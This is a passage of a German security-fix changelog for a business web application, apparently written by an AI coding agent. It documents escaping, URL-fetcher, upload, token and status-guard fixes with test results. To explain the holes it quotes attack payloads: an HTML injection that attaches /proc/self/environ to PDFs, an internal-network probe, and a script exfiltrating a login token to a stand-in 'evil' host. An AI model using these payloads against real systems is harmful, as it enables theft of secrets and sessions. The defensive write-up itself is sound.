frischen Datenbanken:

| | alter Stand | neuer Stand |
|---|---|---|
| bestanden | 761 | 771 |
| fehlgeschlagen | 179 | 180 |
| Fehler | 31 | 20 |

Der erste Durchgang zeigte **18** zusätzliche Fehlschläge — sämtlich die oben
beschriebene Test-Abkürzung. Nach deren Umstellung bleiben **zwei**
Unterschiede, und beide sind nachweislich **keine** Regression:
`test_delivery_address.py` scheitert an `'Schmidt' in c.get('company', '')`,
sobald ein Kunde `company: None` hat — ein Testfehler, der von den Daten
abhängt. Nachgewiesen, indem der **alte** Stand gegen **dieselbe** Datenbank
lief: identischer `TypeError`.

> Der Lauf gegen zwei getrennt gewachsene Datenbanken vergleicht streng
> genommen nicht nur Code. Deshalb ist jeder Unterschied einzeln nachgefasst
> worden, statt sich auf die Summen zu verlassen.

---

### PDFs holen keine Ressourcen mehr, Nutzertexte werden escaped (Audit-Befund #5) – 2026-09-09

**Problem.** Zwei Lücken, die zusammen wirkten.

*Erstens* lief WeasyPrint an **allen fünf** Aufrufstellen ohne `url_fetcher`.
Der Standard-Fetcher öffnet `file://` und `http(s)://`, und
`<a rel="attachment" href="…">` hängt die Zieldatei sogar als Anhang ins PDF.

*Zweitens* entstehen die Belege aus f-Strings, in die Kundendaten, Artikeltexte
und Firmeneinstellungen **ungeescapt** eingesetzt wurden. Ein `_escape`-Helfer
war zwar vorhanden — benutzt hat ihn niemand (zwei Treffer im ganzen
`pdf_service.py`, beide die Definition selbst).

Zusammen genügte ein Kunde mit dem Firmennamen

```
Musterfirma<a rel="attachment" href="file:///proc/self/environ">.</a>
```

und **jedes** Angebot an diesen Kunden lieferte die Umgebungsvariablen des
Servers als Anhang mit: `MONGO_URL` samt Passwort, `JWT_SECRET`,
`RESEND_API_KEY`. `<img src="http://mongodb:27017/">` erreichte das interne
Docker-Netz, `<style>body{display:none}</style>` ergab eine leere Rechnung.

**Fix.** Neues `services/pdf_security.py` mit `restricted_url_fetcher` (nur
`data:`-URIs, alles andere wird abgelehnt und geloggt) und den Helfern `esc`,
`esc_multiline`, `esc_deep`. Der Filter hängt an allen fünf Stellen:
`pdf_service` (zweimal), `routes/logistics.py` (Pickliste, Lieferschein) und
`einvoice_generator`.

> **Der Filter allein trägt schon.** Selbst wenn beim Escaping eine Stelle
> übersehen würde, kommt kein `file://` und kein `http://` mehr durch. Das
> Escaping schließt den Rest: Markup-Injektion ins Layout.

Escaped wird an der **Quelle**, nicht an jeder der rund 200 Einsetzstellen:

| Stelle | was |
|---|---|
| `_format_customer`, `_format_supplier` | Firma, Namen, Adresse (die `<br>` setzt die Funktion selbst) |
| `set_company_info` | alle Firmeneinstellungen einmalig — sie stehen in Kopf, Fuß und Zahlungsblock jedes Belegs |
| `_build_item_specs`, `_decorate` | Material, Optik, Druck, Motiv, Maße, Schmücktexte |
| `_render_position_row`, Positionsschleifen | Produktname, Artikelnummer, Beschreibung |
| Vorlagen Rechnung, Angebot, AB, Gutschrift | Belegnummern, Bemerkungen, Lieferadresse, Grund |
| Vorlagen Laufzettel, Pickliste, Bestellung, Mahnung | Beleg einmal per `esc_deep` am Eingang |

> **`esc_deep` nur dort, wo es passt.** Laufzettel und Pickliste setzen ihre
> Werte an je zwei Dutzend Stellen direkt ein; sie einzeln zu escapen wäre
> fehleranfällig. Das fertige `items_html`/`articles_html` bekommen die
> Vorlagen getrennt und läuft bewusst **nicht** durch `esc_deep` — sonst wäre
> die Tabelle als Text sichtbar. Zahlen bleiben Zahlen, weil die Vorlagen mit
> ihnen rechnen.

> **Nicht doppelt escapen.** Die Spezifikationsliste mischt Rohwerte mit dem
> bereits escapten HTML aus `template_renderer` (§5.1). Deshalb sind die
> Rohwerte einzeln escaped und die Liste als Ganzes nicht — sonst stünde bei
> jedem Template-Feld `&amp;lt;` im Beleg.

**Betroffene Dateien:** `backend/services/pdf_security.py` (neu),
`backend/services/pdf_service.py`, `backend/services/templates/` (invoice,
sales_quote, order_confirmation, credit_note, purchase_order, dunning,
running_sheet, packing_list), `backend/routes/logistics.py`,
`backend/einvoice_generator.py`, `backend/tests/test_pdf_escaping.py` (neu),
`AUDIT.md`.

**Verifikation.** `pytest tests/test_pdf_escaping.py` → **19 passed**. Der Test
setzt in **jedes** nutzerbefüllbare Feld die Nutzlast `<b>PWNED</b>` und prüft
je Belegart, dass sie im erzeugten HTML nicht roh vorkommt — und dass die
escapte Form da ist, damit der Test nicht ins Leere greift. Abgedeckt sind
Rechnung, Angebot, Auftragsbestätigung, Gutschrift, Bestellung, Mahnung,
Laufzettel und Pickliste. Der Ressourcen-Filter ist einzeln geprüft (`file://`,
`http://`, `https://`, `ftp://`, Netzwerkpfad werden abgelehnt, `data:` kommt
durch), und ein Test durchsucht den Quellbaum nach `weasyprint.HTML(` **ohne**
`url_fetcher` — ein vergessener Aufruf wäre genau das Loch.

A/B-Lauf gegen zwei laufende Stände: **179/761/31 gegen 178/762/31** — und
**null** Tests, die nur im neuen Stand scheitern.

> **Nicht verifizierbar: das gerenderte PDF.** Auf diesem Rechner bricht
> WeasyPrint beim Textsatz ab (`pango_context_set_round_glyph_positions` fehlt
> in der alten GTK-Runtime unter `C:\Program Files\Gtk-Runtime`, die trotz
> `WEASYPRINT_DLL_DIRECTORIES` gewinnt). Das trifft **beide** Stände
> gleichermaßen: je zehn 500er auf den PDF-Endpunkten, identisch. Geprüft ist
> deshalb das erzeugte **HTML**, in dem das Escaping sitzt. Auf dem
> Linux-Server ist ein Beleg-PDF nach dem Deploy einmal von Hand zu öffnen.

**Unberührt:** Die ZUGFeRD-Anlage. Sie wird als `weasyprint.Attachment(string=…)`
direkt aus Bytes gebaut und läuft nicht über den Ressourcen-Weg.

---

### Lagerentnahme wird atomar (Audit-Befund #6) – 2026-09-09

**Problem.** Drei Stellen lasen eine Menge, verrechneten sie in Python und
schrieben das Ergebnis **absolut** zurück. Zwischen Lesen und Schreiben liegt
ein `await`; zwei gleichzeitige Vorgänge lasen damit denselben Stand und
schrieben beide ihr Ergebnis.

Gemessen gegen den alten Stand (echte MongoDB, `asyncio.gather`):

| Szenario | entnommen | Restbestand | Summe |
|---|---|---|---|
| 2 × 8.000 auf 10.000 | 10.000 | 0 | 10.000 (unauffällig) |
| **10 × 1.500 auf 10.000** | **15.000** | **8.500** | **23.500** |
| **5 × 3.000 auf 10.000** | **15.000** | **1.000** | **16.000** |
| **Split 2 × 800 auf 1.000** | beide erfolgreich | 200 + 1.600 | **1.800** |

Es gingen also 15.000 Stück raus, während der Bestand weiterhin 8.500 anzeigte
— und der Restposten-Split brachte die Menge schlicht doppelt in Umlauf.

**Fix.**

- `perform_lager_pick` entnimmt über den neuen Helfer `_consume_from_lot`:
  ein `find_one_and_update` mit dem Filter `quantity_production >= take` und
  `$inc` — eine einzige Operation, die entweder ganz oder gar nicht greift.
  Greift sie nicht, war jemand schneller; dann wird mit dem **neuen** Stand
  bis zu dreimal erneut versucht, statt das Los blind zu überspringen.
- `split_off_quantity` **reserviert zuerst** die Menge am Original (derselbe
  gefilterte `$inc`) und legt erst danach die neue Position an. Vorher lief es
  andersherum. Scheitert das Anlegen, wird die Reservierung zurückgenommen —
  sonst wäre die Menge verschwunden, ohne dass es die Position gibt.
- `pick-stock` schreibt die Buchführung der AB mit `$inc`/`$push` statt
  absolutem `$set`.

> **Keine Transaktionen.** Die wären der Lehrbuchweg, brauchen aber ein
> Replica-Set; die Anwendung läuft gegen ein einzelnes MongoDB
> (`docker-compose.server.yml`). Atomare Einzeldokument-Updates lösen genau
> dieses Problem und kommen ohne Umbau der Infrastruktur aus.

**Zwei Fehler, die erst der Test gefunden hat:**

1. Beim Umbau von `split_off_quantity` ist die Variable `remaining`
   weggefallen, die weiter unten für die Rückmeldung gebraucht wird —
   `NameError` bei **jedem** Split. Sie wird jetzt aus dem *geschriebenen*
   Stand gelesen statt aus `available - quantity` gerechnet.
2. `$inc` und `$push` scheitern an `null`: `picked_quantity` und `stock_picks`
   sind `Optional[...] = None` und stehen nach einem Durchlauf durch ein
   `response_model` **mit dem Wert null** im Dokument — genau die Konstellation,
   die `test_auslagern_nach_freigabe_ueber_das_ganze_dokument` festhält. Der
   Server antwortete mit 500. Beide Felder werden jetzt vorher normalisiert.

**Betroffene Dateien:** `backend/services/logistics_service.py`,
`backend/routes/sales.py`, `backend/tests/test_stock_race.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_stock_race.py` → **4 passed**. Der Test
spricht den Dienst direkt an (nicht über HTTP) und lässt die Entnahmen mit
`asyncio.gather` echt gleichzeitig laufen; er legt sich eine eigene Datenbank
an und löscht sie wieder. Dieselben Szenarien gegen den **alten** Stand
gemessen — Tabelle oben. Neuer Stand: alle vier ergeben `entnommen + Rest =
Ausgangsmenge`, und beim Split kommt genau einer durch.

> **Nicht jede Verschränkung trifft die Lücke.** Der Fall mit nur zwei
> Entnahmen lief auch im alten Stand sauber durch — hätte ich nur den geprüft,
> wäre der Befund als „nicht reproduzierbar" durchgerutscht. Die Fälle mit mehr
> Gleichzeitigkeit zeigen ihn zuverlässig, und deshalb stehen sie im Test.

A/B-Lauf über die gesamte Suite, beide Stände auf frischen Datenbanken:
**178 failed / 762 passed / 31 errors — identisch**, und die Mengen der
fehlschlagenden Tests sind deckungsgleich (null Unterschiede in beide
Richtungen).

---

### E-Mail-Versand abgesichert (Audit-Befund #7, teilweise) – 2026-09-09

**Problem.** Fünf Endpunkte verschicken Post über das Resend-Konto der Firma
und nahmen Empfänger, Betreff, Text **und** Anhang unverändert aus dem Request:

- Der Freitext landete **roh** im Mail-HTML (`custom_message` →
  `email_service`). Ein Mitarbeiter konnte damit beliebiges Markup und
  beliebige Links unterbringen — abgeschickt mit Absenderadresse und Briefkopf
  der Firma. Das ist der Baustein, der eine Phishing-Mail überzeugend macht.
- Der Anhang hatte weder Endungs- noch Größenprüfung. Eine `.exe` als Base64
  ging genauso raus wie ein PDF.
- Die Abweichungs-Mail im Wareneingang war vollends frei: Empfänger, Betreff
  und HTML-Rumpf kamen aus dem Request, ein Belegbezug war **optional**. Damit
  war der Endpunkt ein allgemeiner Mailversand.

**Fix.** Neues `utils/mail_guard.py`:

| Helfer | wirkt auf |
|---|---|
| `clean_recipient` | Adressformat, keine Umbrüche, keine Mehrfachadressen im Feld |
| `clean_subject` | Umbrüche raus, auf 200 Zeichen begrenzt, Rückfall auf die Vorgabe |
| `clean_text_block` | escaped, `\n` bleibt als `<br>` |
| `clean_attachment` | Endung gegen `ALLOWED_EXTENSIONS`, Größe gegen `MAX_CUSTOMER_FILE_BYTES`, Pfad aus dem Dateinamen, Base64 geprüft |

Angewandt auf alle fünf Versender. Der Freitext wird zentral in
`email_service` escaped, damit greift es für alle Aufrufer auf einmal. Die
**Abweichungs-Mail** verlangt jetzt zwingend `order_id` + `item_index`, und
beide müssen auf eine existierende Bestellposition zeigen — der Endpunkt kann
nur noch das, wofür er da ist.

> **Bewusst nicht umgesetzt: die Beschränkung der Empfänger** auf hinterlegte
> Adressen, wie im Auditbericht vorgeschlagen. Beide Mail-Dialoge haben ein
> **freies Adressfeld** (`customEmail`, `type="email"` in
> `sales/quote/EmailModal.js` und `purchase/purchase-order-detail/EmailModal.js`),
> und CLAUDE.md §5.9 beschreibt genau diesen Fall („bei einer frei eingetippten
> Adresse"). Eine harte Positivliste bräche also dokumentiertes Verhalten.
>
> Das ist eine **kaufmännische Entscheidung**, keine technische: Soll ein
> Mitarbeiter einen Beleg an eine beliebige Adresse schicken dürfen? Wenn nein,
> ist die Positivliste einfach nachzurüsten (`clean_recipient` ist die eine
> Stelle dafür). Bis dahin gilt: der Empfänger ist frei, der **Inhalt** nicht
> mehr — und seit AUDIT.md #3 kommt ohnehin nur an die Endpunkte, wer das
> Recht am jeweiligen Modul hat.

**Betroffene Dateien:** `backend/utils/mail_guard.py` (neu),
`backend/services/email_service.py`, `backend/routes/warehouse.py`,
`backend/routes/sales.py`, `backend/routes/purchase.py`,
`backend/routes/invoices.py`, `backend/tests/test_mail_guard.py` (neu),
`AUDIT.md`.

**Verifikation.** `pytest tests/test_mail_guard.py` → **35 passed**.
**Kein `send-email` wird dabei aufgerufen** — Resend verschickt mit gültigem
Key echte Mails (CLAUDE.md §5.9). Geprüft sind stattdessen die Helfer und der
Endpunkt bis zur Ablehnung: die Abweichungs-Mail wird ohne Belegbezug mit 400
abgewiesen, und zwar **vor** dem Datenbankzugriff.

Zusätzlich am erzeugten Mail-HTML gegengelesen: ein `<a href>` und ein
`<img onerror>` im Freitext erscheinen in Angebots- **und** Bestellmail nur
noch als Text, nicht als lebendes Markup.

> Ein erster Selbsttest meldete fälschlich „roher Link enthalten": die
> Zeichenkette `href="…"` steht auch in der escapten Fassung, weil
> `clean_text_block` bewusst nur `<` und `>` ersetzt — im Elementinhalt genügt
> das, und Anführungszeichen im Fließtext zu escapen macht deutschen Text nur
> hässlich. Geprüft wird deshalb auf das lebende Tag, nicht auf die Adresse.

A/B-Lauf über die gesamte Suite, beide Stände auf frischen Datenbanken:
**178 failed / 762 passed / 31 errors — identisch**, null Unterschiede in
beide Richtungen. Die Vorschau-Endpunkte der Mails laufen in dieser Suite mit
und decken das Escaping ab.

---

### Datei-Uploads geprüft (Audit-Befund #8) – 2026-09-09

**Problem.** Drei Endpunkte nahmen Dateien per Multipart entgegen und legten
sie **ohne jede Prüfung** auf der Platte ab: Eingangsrechnungen
(`routes/invoices.py`) sowie Frachtdokumente und Kunden-Lieferscheine
(`routes/logistics.py`).

- **Keine Endungsprüfung.** Die Endung auf der Platte kam aus dem Dateinamen
  (`uuid + os.path.splitext(filename)[1]`) — eine `.html` wurde gespeichert
  wie ein PDF.
- **Keine Größenprüfung.** Caddy lässt 100 MB je Anfrage durch, beliebig oft.
- **Der Inhaltstyp kam vom Client** (`file.content_type`) und landete so in der
  Datenbank. Das Frontend baute daraus einen Blob und öffnete ihn — und
  `blob:`-URLs laufen im **Origin der Anwendung**.

Damit war das die Kette: Ein Mitarbeiter lädt `rechnung.html` mit Inhalt
`<script>fetch('https://evil/?t='+localStorage.token)</script>` und Typ
`text/html` hoch. Der nächste Kollege klickt auf „Ansehen" — und sein Token
liegt beim Angreifer. Gültig 24 Stunden, nicht widerrufbar.

**Fix.** Neues `utils/uploads.py`:

| Helfer | wirkt |
|---|---|
| `safe_extension` | nur Endungen aus `UPLOAD_ALLOWED_EXTENSIONS`, Pfad aus dem Namen entfernt |
| `content_type_for` | Typ **aus der Endung**, nie aus dem Request |
| `check_size` | 25 MB Obergrenze |
| `pruefe_upload` | beides zusammen, gibt `(endung, content_type)` |

`UPLOAD_ALLOWED_EXTENSIONS` ist die Liste der Kundendateien **plus `.xml`** —
eine Eingangsrechnung kann als E-Rechnung eintreffen. Die Kundendatei-Regel
selbst bleibt unverändert, sie hat einen anderen Zweck.

> **`text/html` steht bewusst in keiner Typtabelle.** Alles ohne Eintrag fällt
> auf `application/octet-stream`, und das lädt der Browser herunter, statt es
> darzustellen. Ein Test hält das fest.

Im Frontend zeigt `IncomingInvoicesTab` nur noch **PDFs** in der Vorschau,
alles andere wird heruntergeladen. Das ist die zweite Sperre: der Typ kommt
inzwischen serverseitig aus der Endung, aber die Vorschau soll auch dann sicher
sein, wenn dort später etwas anderes ankommt.

**Betroffene Dateien:** `backend/utils/uploads.py` (neu),
`backend/routes/invoices.py`, `backend/routes/logistics.py`,
`backend/tests/test_upload_guard.py` (neu),
`frontend/src/components/accounting/IncomingInvoicesTab.js`, `AUDIT.md`.

**Verifikation.** `pytest tests/test_upload_guard.py` → **23 passed**. Geprüft
sind die Helfer und der Endpunkt: ein Upload namens `rechnung.html` mit
Skript-Inhalt wird mit 422 abgewiesen, eine zu große Datei mit 413 — beides
**bevor** etwas auf die Platte geschrieben wird. Frontend `npx craco build`
→ „Compiled successfully", `undefcheck` sauber. A/B-Lauf über die gesamte
Suite: **178 failed / 762 passed / 31 errors — identisch**, null Unterschiede.

> Beim ersten Lauf fiel `.xml` durch die Prüfung. Das war kein Testfehler,
> sondern eine zu enge Liste: E-Rechnungen kommen als XML. Ergänzt statt den
> Test angepasst.

---

### Downloads mit kurzlebigem Token statt Anmelde-Token in der URL (Audit-Befund #9) – 2026-09-09

**Problem.** Beleg-PDFs öffnet das Frontend per `window.open`, und dabei lässt
sich kein `Authorization`-Header setzen. Deshalb hing das **Anmelde-Token** als
`?token=` an der URL — 24 Stunden gültig, mit vollem Zugriff auf die gesamte
API. Es landete damit an drei Stellen im Klartext:

- im **uvicorn-Access-Log** (die Request-Zeile enthält den Query-String) und
  von dort in `docker logs`,
- in der **Browser-History**,
- in der **Adresszeile** des geöffneten Tabs, weil Beleg-PDFs bewusst `inline`
  ausgeliefert werden.

**Fix.** Ein zweiter Token-Typ: `create_download_token(user_id, path)` erzeugt
ein Token mit `scope: "download"`, dem Zielpfad und **zwei Minuten**
Lebensdauer. Geholt wird es unmittelbar vor dem Klick über
`POST /auth/download-token`.

`get_current_user` unterscheidet jetzt beide Wege:

| Herkunft | Anmelde-Token | Download-Token |
|---|---|---|
| `Authorization`-Header | erlaubt | **abgelehnt** |
| `?token=` | **abgelehnt** | erlaubt, aber nur für den eingetragenen Pfad |

Beide Richtungen sind nötig: ohne die erste wäre ein Download-Token ein
Generalschlüssel, ohne die zweite bliebe der alte Weg offen.

> **Die Reihenfolge im Frontend ist nicht kosmetisch.** `window.open` muss
> **synchron aus der Klick-Geste** laufen, sonst greift der Popup-Blocker.
> `oeffneUndNavigiere` öffnet deshalb zuerst ein leeres Fenster, holt danach
> das Token und leitet das Fenster um. Erst Token holen und dann öffnen hätte
> in jedem Browser mit Popup-Schutz einen Fehler ergeben.

Dazu läuft uvicorn mit `--no-access-log`. Die Download-Token sind zwar kurz
und pfadgebunden, im Log haben sie trotzdem nichts zu suchen. Wer Zugriffe
mitschreiben will, macht das in Caddy, wo sich die Felder auswählen lassen.

**Betroffene Dateien:** `backend/routes/helpers/auth.py`,
`backend/routes/helpers/__init__.py`, `backend/routes/auth.py`,
`backend/Dockerfile`, `backend/tests/test_download_token.py` (neu),
`backend/tests/test_customer_files.py`, `frontend/src/utils/downloadFile.js`
und **14 Aufrufstellen**, die jetzt `await` verwenden und deren Handler `async`
sind, `AUDIT.md`.

**Verifikation.** `pytest tests/test_download_token.py` → **14 passed**.
Geprüft ist beides: ein Anmelde-Token als `?token=` wird abgewiesen, ein
Download-Token für einen **fremden Pfad** ebenfalls, und ein Download-Token im
Header öffnet nicht die API. Der Ausgabe-Endpunkt lehnt fremde Pfade ab
(absolute URLs, `..`, Pfade außerhalb `/api/`). Ein Test liest zusätzlich
`downloadFile.js` und stellt sicher, dass dort kein `localStorage.getItem('token')`
mehr steht.

Frontend `npx craco build` → „Compiled successfully", `undefcheck` sauber.
A/B-Lauf über die gesamte Suite: **alter Stand 181/759/31, neuer Stand
178/762/31 — null Tests scheitern nur im neuen Stand.** Die drei Unterschiede
liegen umgekehrt: `test_customer_files.py` hängte bisher das Anmelde-Token an
die Download-URL und ist auf den neuen Endpunkt umgestellt, den es im alten
Stand nicht gibt.

> Der Build war hier das schärfste Werkzeug: `await` außerhalb einer
> `async`-Funktion ist ein Syntaxfehler, er hat alle 14 Handler zuverlässig
> aufgezeigt.

---

### Webhook-URLs aus Code und Bundle entfernt (Audit-Befund #2, Codeseite) – 2026-09-09

**Ausgangslage.** Der Betreiber hat den **Resend-Key rotiert** — der in der
Git-Historie liegende Schlüssel ist damit tot. Offen blieben die beiden
Make.com-Webhooks, und die waren nicht rotiert.

**Warum das zählt.** Eine Make.com-Webhook-URL ist ein Zugangsdatum: wer sie
kennt, löst das Szenario aus und verbraucht das Kontingent. Sie stand an zwei
Stellen:

- **Transportkalkulation:** als Vorgabe in `routes/helpers/logistics.py` —
  also im Repo, das aus einer fremden Sandbox stammt.
- **Preiskalkulation:** in `frontend/src/.../calcUtils.js`, und das Frontend
  rief Make.com **direkt aus dem Browser** auf. Die URL ging damit an jeden,
  der die Seite je geladen hat.

**Fix.**

- Beide URLs kommen ausschließlich aus der Umgebung
  (`MAKE_TRANSPORT_WEBHOOK_URL`, `MAKE_PRICECALC_WEBHOOK_URL`). Fehlt eine,
  meldet der Endpunkt **503**, statt still auf einen im Repo stehenden Wert
  zurückzufallen.
- Neuer Proxy `POST /api/price-calculations/webhook` in `routes/purchase.py`.
  Das Frontend ruft ihn über `apiClient` auf; das Ziel ist **nicht** vom
  Client beeinflussbar. Damit verlässt die URL das Bundle.
- Logzeilen maskieren die URL (`maskiere_webhook`) — sie ist selbst das
  Geheimnis und hatte in `docker logs` nichts zu suchen.

**Betroffene Dateien:** `backend/routes/helpers/logistics.py`,
`backend/routes/helpers/__init__.py`, `backend/routes/logistics.py`,
`backend/routes/purchase.py`, `backend/tests/test_webhook_secrets.py` (neu),
`frontend/src/components/purchase/inquiry/calcUtils.js`,
`frontend/src/components/purchase/inquiry/AllCalcModal.js`, `.env.example`,
`deploy/server.env.example`, `docker-compose.yml`, `docker-compose.server.yml`,
`CLAUDE.md`, `AUDIT.md`.

**Verifikation.** `pytest tests/test_webhook_secrets.py` → **9 passed**. Ein
Test durchsucht **Backend und Frontend** nach dem Muster einer
Make.com-Webhook-URL und schlägt bei jedem Treffer fehl — damit fällt auch ein
künftiges Wiedereinfügen auf. Geprüft ist außerdem, dass ohne Variable ein 503
kommt (kein stiller Rückfall) und dass die Maskierung den Schlüsselteil nicht
zeigt. Im **gebauten** Frontend-Bundle: kein Treffer auf `hook.eu2.make.com`.
A/B-Lauf über die gesamte Suite: null Tests, die nur im neuen Stand scheitern.

**Was der Betreiber noch tun muss:**

1. **Beide Make.com-Webhooks neu erzeugen** und die neuen URLs in
   `deploy/server.env` eintragen. Die alten sind seit Jahren im Repo und im
   Browser-Bundle gewesen.
2. **JWT-Secret auf dem Server** neu setzen, falls dort je der Wert aus der
   Historie lief (`business-central-secret-key-2024-production-change-this`).
   Ein Wechsel meldet alle Nutzer ab.

> **Offen: die Git-Historie.** `backend/.env` mit altem Resend-Key und
> JWT-Secret steckt weiterhin in der Historie (`git show 5b582401:backend/.env`).
> Der Key ist rotiert, der praktische Schaden also begrenzt; die Bereinigung
> mit `git filter-repo` ist trotzdem sinnvoll — sie erfordert aber einen
> Force-Push und ein Neu-Klonen aller Arbeitskopien und ist deshalb **nicht**
> ohne ausdrückliche Freigabe ausgeführt worden.

---

### Konfiguration nur noch für Admins, mit Prüfung (Audit-Befund #11) – 2026-09-09

**Problem.** `PUT /settings/business-rules` nahm ein rohes `dict` und schrieb
es per `$set` in die Datenbank — für **jeden** angemeldeten Mitarbeiter. Daran
hängen Nummernkreise, DATEV-Konten samt Berater- und Mandantennummer,
Materialdichten, die Gewichtsformel und die Klischee-Rundung.

Die **E-Mail-Anlagen** (z. B. die AGB, die mit jedem Angebot und jeder Rechnung
an Kunden gehen) prüften nur die Dateiendung. `AGB.pdf` mit beliebigem Inhalt
und beliebiger Größe ging damit durch.

**Fix.**

- `PUT /settings/business-rules` verlangt `require_admin`.
- **Blockliste** `BUSINESS_RULE_BLOCKS`: unbekannte Top-Level-Schlüssel werden
  mit 422 abgewiesen, der Rest gefiltert. Die Liste ist gegen das **echte**
  Dokument abgeglichen (elf Blöcke plus `datev`), ein Test hält das fest —
  eine zu enge Liste bräche sonst das Speichern der Einstellungsseite.
- **Nummernkreis-Präfix** wird gegen `^[A-Z][A-Z0-9]{0,5}$` geprüft. Das ist
  nicht nur Kosmetik: das Präfix wandert in den Dateinamen des erzeugten PDFs
  (`pdf_service.generate_pdf`), mit `../` ließe sich außerhalb des Zielordners
  schreiben (AUDIT.md #28, damit ebenfalls geschlossen).
- **E-Mail-Anlagen**: `_pruefe_pdf_anlage` prüft Endung, Base64, Größe **und
  die Magic Bytes** (`%PDF`). Der letzte Punkt ist der eigentliche: eine Datei
  namens `AGB.pdf` mit ganz anderem Inhalt hätte sonst unter diesem Namen an
  jeden Kunden gehen können.

> **Oberfläche und Backend gehen jetzt zusammen.** `/settings/business-rules`
> und `/settings/database` sind in `App.js` und in der Seitenleiste
> `adminOnly`. Vorher sah ein Mitarbeiter mit `can_view_settings` beide Seiten
> und bekam beim Speichern ein 403 — beim Datenbank-Reset war das schon vorher
> so (im Bericht als eigener Nebenbefund vermerkt).

**Betroffene Dateien:** `backend/routes/settings.py`,
`backend/tests/test_settings_guard.py` (neu), `frontend/src/App.js`,
`frontend/src/components/Sidebar.js`, `AUDIT.md`.

**Verifikation.** `pytest tests/test_settings_guard.py` → **31 passed**.
Geprüft sind die Präfix-Regel (inklusive `../../etc` und `..`), die
Vollständigkeit der Blockliste gegen die im Betrieb vorhandenen Blöcke, die
Anlagen-Prüfung (echtes PDF durch, HTML mit PDF-Namen abgewiesen, zu groß,
kaputte Base64) und dass der Endpunkt tatsächlich `require_admin` trägt. Zwei
Tests lesen `App.js` und `Sidebar.js` und stellen sicher, dass die Oberfläche
dazu passt. Frontend `npx craco build` → „Compiled successfully".

A/B-Lauf gegen den gemergten Stand ohne #11: **180/969/31 gegen 181/968/31**.
Der eine Unterschied ist `test_split_off.py::test_los_ohne_herkunft_…`, der
bekannte datenabhängige Test — er besteht isoliert auf **beiden** Ständen, und
#11 fasst nur `settings.py` und zwei Frontend-Dateien an, nichts am Lager.

---

### Statuswächter im Verkauf (Audit-Befund #12) – 2026-09-09

**Problem.** Drei Lücken im Ablauf Angebot → Bestellung:

1. **`approve` prüfte den Status nicht.** Ein bereits bestelltes Angebot
   (`ordered`) fiel durch einen zweiten Klick auf „Freigeben" zurück auf
   `approved` — und damit war `convert-to-purchase-order` wieder erreichbar.
2. **`convert-to-purchase-order` prüfte nicht auf vorhandene Bestellungen.**
   Der Status `ordered` ist dort ausdrücklich erlaubt (gedacht als
   Wiederholung nach einem Abbruch), aber ein zweiter Klick erzeugte einen
   kompletten zweiten Bestellsatz mit neuer BEST-Nummer über dieselben
   Positionen. Im Wareneingang entstanden dazu doppelte Packing-Items.
3. **`DELETE` prüfte gar nichts.** Ein Angebot mit Bestellung oder AB ließ
   sich löschen; die Folgebelege ziehen ihren Inhalt aber aus dem Angebot
   (`resolve_confirmation_items`, `find_confirmation_for_order`,
   Druckdaten-Kette §5.9) und liefen danach ins Leere.

**Fix.**

| Endpunkt | neu |
|---|---|
| `approve` | 409 aus `ordered`, `converted`, `cancelled` heraus |
| `convert-to-purchase-order` | 409, wenn es schon nicht-stornierte Bestellungen zum Angebot gibt, mit Nennung der Nummern |
| `DELETE` | 409 bei Status `ordered`/`converted` **oder** vorhandenen Folgebelegen, mit Nennung der Belege |

> **Ein erneutes Freigeben eines bereits freigegebenen Angebots bleibt
> erlaubt.** Die Freigabe-Maske darf eine geänderte Auswahl nachtragen; das
> ist ein normaler Arbeitsschritt. Gesperrt wird nur der Rückweg aus einem
> Status, in dem schon bestellt wurde.

> **Ein freigegebenes Angebot ohne Folgebeleg bleibt löschbar.** Daran hängt
> nichts, das ins Leere laufen könnte — die Sperre greift an der tatsächlichen
> Abhängigkeit, nicht am Status allein.

**Betroffene Dateien:** `backend/routes/sales.py`,
`backend/tests/test_quote_status_guards.py` (neu), `AUDIT.md`.

**Verifikation.** `pytest tests/test_quote_status_guards.py` → **8 passed**
gegen die laufende API. Die Gegenprobe gegen den Stand **ohne** #12 zeigt die
Lücke live:

| Test | ohne #12 |
|---|---|
| erneute Freigabe nach dem Bestellen | `{"message":"Quote approved successfully"}` |
| zweite Bestellung | legt real `BEST-2026-00048` an |
| Löschen trotz Bestellung | `{"message":"Sales quote deleted successfully"}` |

Mit #12 antworten alle drei mit 409.

A/B-Lauf über die gesamte Suite (#11 und #12 gemeinsam gegen den gemergten
Stand): drei Unterschiede, alle **datenabhängig** und keine Regression —
`test_split_off.py::test_los_ohne_herkunft_…` (bekannt) und zwei aus
`test_variant_name_fix.py`, die auf **beiden** Ständen scheitern, wenn man sie
einzeln laufen lässt. #12 fasst ausschließlich `routes/sales.py` an.

---

### Statuswächter bei den Rechnungen (Audit-Befund #13) – 2026-09-09

**Problem.** Eine Rechnung ist ein Buchungsbeleg — im Code war sie ein
beliebig überschreibbares Dokument. Fünf Lücken auf einmal:

1. **Ändern und Löschen in jedem Zustand.** Auch `paid`, `storniert` und nach
   `datev_exported_at`. Der Doppelbuchungsschutz des DATEV-Exports (§5.7) hängt
   genau an diesem Feld und sieht eine spätere Änderung nicht — Stapel und
   System laufen auseinander, ohne dass es jemandem auffällt.
2. **`PUT /status` ohne Richtung.** `paid → draft`, danach neue Beträge: der
   Zahlungseingang war spurlos weg.
3. **Storno und Gutschrift wussten nichts voneinander.** Beides zur selben
   Rechnung heißt, der Kunde bekommt zweimal Geld zurück.
4. **Vorkasse überschrieb `paid_amount`** und setzte *jede* Rechnung auf
   `paid` — auch bei einer Anzahlung von 100 EUR auf 595 EUR. Die Rechnung
   verschwand damit aus dem Mahnwesen.
5. **Schlussrechnungen beliebig oft.** `vorkasse_invoice_id` wurde jedes Mal
   überschrieben; alle waren beim Kunden fällig, nur die letzte noch auffindbar.

**Fix.** Drei kleine Wächter in `routes/invoices.py`, an den Endpunkten
aufgerufen statt in jeder Route neu geschrieben:

```python
FINALE_STATUS = ("paid", "storniert")

assert_aenderbar(invoice, aktion)     # DATEV-Export oder Endzustand -> 409
assert_status_wechsel(invoice, neu)   # aus einem Endzustand kein Rückweg
folgebelege_der_rechnung(db, invoice) # Gutschrift/Storno/Schlussrechnung/Mahnung
```

**Wo der Wächter bewusst *nicht* greift**, ist die eigentliche Denkarbeit:

| Weg | erlaubt nach `paid` / DATEV-Export? | warum |
|---|---|---|
| `PUT /invoices/{id}` | nein | Beträge sind gebucht |
| `DELETE` | nein | dito, zusätzlich Folgebelege |
| `PUT /status` | nur *in* den Endzustand hinein | eine exportierte Rechnung wird später bezahlt |
